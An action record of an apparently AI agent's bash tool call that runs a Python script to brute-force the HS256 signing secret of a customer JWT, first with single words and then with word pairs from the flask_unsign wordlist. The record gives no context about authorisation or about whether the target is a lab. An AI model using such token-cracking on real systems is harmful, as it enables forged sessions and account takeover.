# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\n# brute all.txt words joined with '_', '-', ' '  pairs up to 2 words\nwl='/home/djx/.local/lib/python3.10/site-packages/flask_unsign_wordlist/wordlists/all.txt'\nseps = [b'_', b'-', b'', b' ']\nn=0\nfound=None\nwords = []\nfor line in open(wl,'rb'):\n    w=line.rstrip(b'\\n').rstrip(b'\\r')\n    if w and len(w) \u003c= 20:\n        words.append(w)\nprint('word count', len(words))\nimport itertools, sys\nfor a in words:\n    if found: break\n    for sep in seps:\n        k = a + sep\n        n += 1\n        if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=k; break\nprint('phase1 attempts', n, 'found', found)\nif not found:\n    for a in words[:2000]:\n        if found: break\n        for b in words[:2000]:\n            if found: break\n            for sep in seps:\n                k = a + sep + b\n                n += 1\n                if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n                    found=k; break\n    print('phase2 attempts', n, 'found', found)\nEOF","timeout":600},"identifier":"jwt_key_combo_brute"}
```

